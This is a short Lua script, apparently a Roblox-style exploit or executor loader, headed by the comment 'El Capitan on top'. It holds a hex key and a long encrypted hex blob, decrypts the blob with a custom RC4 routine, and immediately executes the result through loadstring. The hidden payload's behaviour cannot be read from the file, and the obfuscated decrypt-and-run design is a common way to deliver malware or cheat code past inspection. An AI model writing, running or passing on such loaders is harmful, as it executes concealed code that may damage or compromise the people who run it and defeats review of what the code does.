--[[ ⚓ El Capitan on top ]]
local k="11938623e6596cfd1b54ec09299161dfb9d42a7b57f807cc0c0f1ccb5333e0d8"
local d="fd5ac58cf2a10360aba6a42b07dd13ac5c44d4b2f95c8910659d310f1e166c6a6033d272a5b1333183ce0843753ee6d78f3c71eb78733f32de22a67a0deb31f219164f135674b93e9805ca8358a77a80ca6abacb31ccf9de8e3b20683b8b114572eaee4617738150fa749db4b9bfa74f5f0cd36d23f75887d46d8caa395bc496a8ef9fae27249af0695ed61f38cedabe24606f1280f62ff09623c3702b9b57887892f84942c21e3ea15ffdfa32fe058d5c57dc1992c0dfe7724f513d86cf1611fb640e3b25d1c30fa421333ac656037027401e5aac03686a00d22a9c43f68c46ee702d66d57ec4e5844278b2b4a6b9f469bc21ca65da39009b6d766ee14c1da24fb69206dc795916f6ce16f1cbf371aff0829a05c5c57f1dcf6f3f2f8a68776a98307af745b5613befc7aaf141b63574d3bc8c905f43c3927f716f42ac6610e35c5a5235138a083a2ff1aba055c401b8a2582a962804814a232fc74020201c96d71136dfdaab479e4a31f328280bc1d5f6540648eaea2af76efdf8b00acfbe4560cd0c6c3c0692bb5dad3221dfc47b3b8572ac944cf7905374d08c96048ed439e9e388bdce77d385ff093f6907563e8aa9c36cea508bc4d15a354963a77ab670bd44d6a59c32857bbae3ff384e1cc608d5ad1d138cbce2367e52446786849c79e30850"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
